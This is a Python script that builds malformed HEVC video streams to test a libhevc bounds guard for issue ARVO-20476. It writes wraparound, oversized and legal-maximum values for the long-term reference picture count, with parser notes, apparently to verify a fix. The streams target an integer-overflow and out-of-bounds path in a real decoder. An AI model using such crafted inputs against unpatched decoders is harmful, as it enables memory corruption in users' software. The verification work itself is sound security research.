#!/usr/bin/env python3
# R71 libhevc ARVO-20476: hand-crafted HEVC attack streams
# Proves the psh.c num_long_term_pics guard under all attacker strategies:
#   wrap  = unsigned-wraparound attack (value ~ 2^32 - k + j)
#   large = direct large value 0x80000011 (old false geometry)
#   maxlt = legal maximum (15 entries) - shows in-bounds
# All NALs: VPS(32) SPS(33) PPS(36) TRAIL_R slice(1, P-slice so num_poc==0 -> IGNORE_SLICE)

class BW:
    def __init__(self):
        self.bits = []
    def u(self, val, n):
        for i in range(n - 1, -1, -1):
            self.bits.append((val >> i) & 1)
    def f(self, s):
        for c in s:
            self.bits.append(1 if c == '1' else 0)
    def ue(self, val):
        v = val + 1
        nbits = v.bit_length()
        info_bits = nbits - 1
        self.u(0, info_bits)          # leading zeros
        self.u(1, 1)                  # stop bit
        self.u(v - (1 << info_bits), info_bits)
    def se(self, val):
        if val <= 0:
            k = -2 * val
        else:
            k = 2 * val - 1
        self.ue(k)
    def trailing(self):
        self.bits.append(1)
        while len(self.bits) % 8:
            self.bits.append(0)
    def bytes(self):
        assert len(self.bits) % 8 == 0
        out = bytearray()
        for i in range(0, len(self.bits), 8):
            b = 0
            for j in range(8):
                b = (b << 1) | self.bits[i + j]
            out.append(b)
        return bytes(out)

def ptl(w):
    w.u(0, 2)          # profile_space
    w.u(0, 1)          # tier
    w.u(1, 5)          # profile_idc = 1 (Main)
    w.f('01000000000000000000000000000000')  # compat flags (bit1 set)
    w.u(1, 1)          # progressive
    w.u(0, 1)          # interlaced
    w.u(0, 1)          # non_packed
    w.u(1, 1)          # frame_only
    w.u(0, 44)         # reserved zero 44
    w.u(30, 8)         # level_idc

def nal(nal_type, rbsp):
    # 2-byte NAL header, layer 0, temporal_id_plus1 = 1
    hdr = bytes([(nal_type << 1) & 0x7E | 0x00, 0x01])
    payload = hdr + rbsp
    # emulation prevention: 00 00 {00..03} -> 00 00 03 {..}
    out = bytearray()
    zeros = 0
    for b in payload:
        if zeros >= 2 and b <= 3:
            out.append(3)
            zeros = 0
        out.append(b)
        zeros = zeros + 1 if b == 0 else 0
    return b'\x00\x00\x00\x01' + bytes(out)

def build_vps():
    w = BW()
    w.u(0, 4)          # vps_id
    w.u(3, 2)          # reserved_three_2bits
    w.u(0, 6)          # max_layers_minus1
    w.u(0, 3)          # max_sub_layers_minus1
    w.u(1, 1)          # temporal_id_nesting
    w.u(0xFFFF, 16)    # reserved_ffff
    ptl(w)
    w.u(1, 1)          # sub_layer_ordering_info_present
    w.ue(3)            # max_dec_pic_buffering
    w.ue(0)            # num_reorder_pics
    w.ue(0)            # max_latency
    w.u(0, 6)          # max_layer_id
    w.ue(0)            # num_layer_sets_minus1
    w.u(0, 1)          # timing_info_present
    w.trailing()
    return nal(32, w.bytes())

def build_sps(num_lt_sps_entries):
    w = BW()
    w.u(0, 4)          # vps_id
    w.u(0, 3)          # max_sub_layers_minus1
    w.u(1, 1)          # temporal_id_nesting
    ptl(w)
    w.ue(0)            # sps_id
    w.ue(1)            # chroma_format_idc = 1 (YUV420) - only 420 accepted (parse_headers.c L1505-1509)
    w.ue(64)           # width  64
    w.ue(64)           # height 64
    w.u(0, 1)          # pic_cropping_flag
    w.ue(0)            # bit_depth_luma_minus8
    w.ue(0)            # bit_depth_chroma_minus8
    w.ue(0)            # log2_max_poc_lsb_minus4 -> 4 bits
    w.u(1, 1)          # sub_layer_ordering_info_present
    w.ue(3); w.ue(0); w.ue(0)
    w.ue(0)            # log2_min_cb_size_minus3 -> 8
    w.ue(1)            # log2_diff_max_min_cb -> ctb 16
    w.ue(0)            # log2_min_tb_minus2 -> 4
    w.ue(0)            # log2_diff_max_min_tb -> 4 (<= ctb 16 ok)
    w.ue(0)            # max_transform_depth_inter
    w.ue(0)            # max_transform_depth_intra
    w.u(0, 1)          # scaling_list_enabled
    w.u(0, 1)          # amp
    w.u(0, 1)          # sao
    w.u(0, 1)          # pcm
    w.ue(0)            # num_short_term_ref_pic_sets
    w.u(1, 1)          # long_term_ref_pics_present_flag  << KEY
    w.ue(num_lt_sps_entries)   # num_long_term_ref_pics_sps
    for i in range(num_lt_sps_entries):
        w.u(2 + i, 4)  # lt_ref_pic_poc_lsb_sps
        w.u(1, 1)      # used_by_curr_pic_lt_sps_flag
    w.u(0, 1)          # sps_temporal_mvp_enable_flag  = 0 (chain C gate)
    w.u(0, 1)          # strong_intra_smoothing
    w.u(0, 1)          # vui_present
    w.u(0, 1)          # sps_extension
    w.trailing()
    return nal(33, w.bytes())

def build_pps():
    # NAL_PPS = 34 (0x44 0x01); NOTE: NAL_VPS=32 dispatch is commented out in
    # ihevcd_nal.c L410-413 -> VPS NALs are a no-op in this build; SPS does not
    # require VPS. So the minimal stream is SPS + PPS + slice.
    w = BW()
    w.ue(0)            # pps_id
    w.ue(0)            # sps_id
    w.u(0, 1)          # dependent_slices_enabled
    w.u(0, 1)          # output_flag_present
    w.u(0, 3)          # num_extra_slice_header_bits
    w.u(0, 1)          # sign_data_hiding
    w.u(0, 1)          # cabac_init_present
    w.ue(0)            # num_ref_idx_l0_default_minus1 -> 1
    w.ue(0)            # num_ref_idx_l1_default_minus1 -> 1
    w.se(0)            # pic_init_qp_minus26
    w.u(0, 1)          # constrained_intra
    w.u(0, 1)          # transform_skip
    w.u(0, 1)          # cu_qp_delta
    w.se(0); w.se(0)   # cb/cr qp offset
    w.u(0, 1)          # slicelevel_chroma_qp
    w.u(0, 1)          # weighted_pred
    w.u(0, 1)          # weighted_bipred
    w.u(0, 1)          # transquant_bypass
    w.u(0, 1)          # tiles
    w.u(0, 1)          # entropy_sync
    w.u(1, 1)          # loop_filter_across_slices
    w.u(0, 1)          # deblocking_control_present
    w.u(0, 1)          # pps_scaling_list_data
    w.u(0, 1)          # lists_modification_present
    w.ue(0)            # log2_parallel_merge_level_minus2
    w.u(0, 1)          # slice_header_extension_present
    w.u(0, 1)          # pps_extension
    w.trailing()
    return nal(34, w.bytes())

def build_slice(num_lt_sps_sps, num_long_term_sps, num_lt_pics_value, lt_entries):
    """TRAIL_R P-slice. lt_entries: list of poc_lsb(4b) values to write as lt pics."""
    w = BW()
    w.u(1, 1)          # first_slice_in_pic_flag
    w.ue(0)            # pps_id
    w.ue(1)            # slice_type = 1 (P)
    w.u(3, 4)          # pic_order_cnt_lsb = 3
    w.u(0, 1)          # short_term_ref_pic_set_sps_flag -> inline
    w.ue(0)            # num_negative_pics
    w.ue(0)            # num_positive_pics
    # long-term section: psh.c order = [L464] if sps->num_lt_ref_pics_sps > 0:
    # num_long_term_sps UEV [L466]; then num_long_term_pics UEV [L473] ALWAYS;
    # the per-entry lt_idx_sps/poc_lsb_lt bits are consumed by the L480 loop
    # AFTER both UEVs (empirically verified via gdb reg trace).
    if num_lt_sps_sps > 0:
        w.ue(num_long_term_sps)
    w.ue(num_lt_pics_value)   # num_long_term_pics (the attack value)
    nbits = (num_lt_sps_sps - 1).bit_length() if num_lt_sps_sps > 1 else 1
    for i in range(num_long_term_sps):
        w.u(min(i, num_lt_sps_sps - 1), nbits)  # lt_idx_sps legal values
    for v in lt_entries:      # i-th lt pic entry
        w.u(v, 4)             # poc_lsb_lt
        w.u(0, 1)             # used_by_curr_pic_lt_flag = 0
        w.u(0, 1)             # delta_poc_msb_present = 0
    # P branch: num_ref_idx_active_override_flag
    w.u(0, 1)
    # num_poc_total_curr == 0 -> IHEVCD_IGNORE_SLICE return (L608) -> clean exit
    w.trailing()
    return nal(1, w.bytes())

import sys
out = sys.argv[1] if len(sys.argv) > 1 else '/root/r71'
streams = {}
# A) wrap attack: lt_sps=3 (k=3), value=0xFFFFFFFD -> sum wraps to 0 <= 15
#    Stream = SPS + PPS + TRAIL_R P-slice (VPS dispatch is dead code in this build)
spsA = build_sps(3)
sliceA = build_slice(3, 3, 0xFFFFFFFD, [])
streams['wrap'] = spsA + build_pps() + sliceA
# B) direct large: lt_sps_sps=0 (skip lt_sps UEV), value=0x80000011 -> unsigned 2^31+17 > 15 -> reject
spsB = build_sps(0)
sliceB = build_slice(0, 0, 0x80000011, [])
streams['large'] = spsB + build_pps() + sliceB
# C) legal max: 15 entries, all in-bounds writes i=0..14
spsC = build_sps(0)
sliceC = build_slice(0, 0, 15, list(range(15)))
streams['maxlt'] = spsC + build_pps() + sliceC
for name, data in streams.items():
    p = out + '_' + name + '.hevc'
    open(p, 'wb').write(data)
    print(p, len(data), 'bytes')
    print(' ', data.hex())
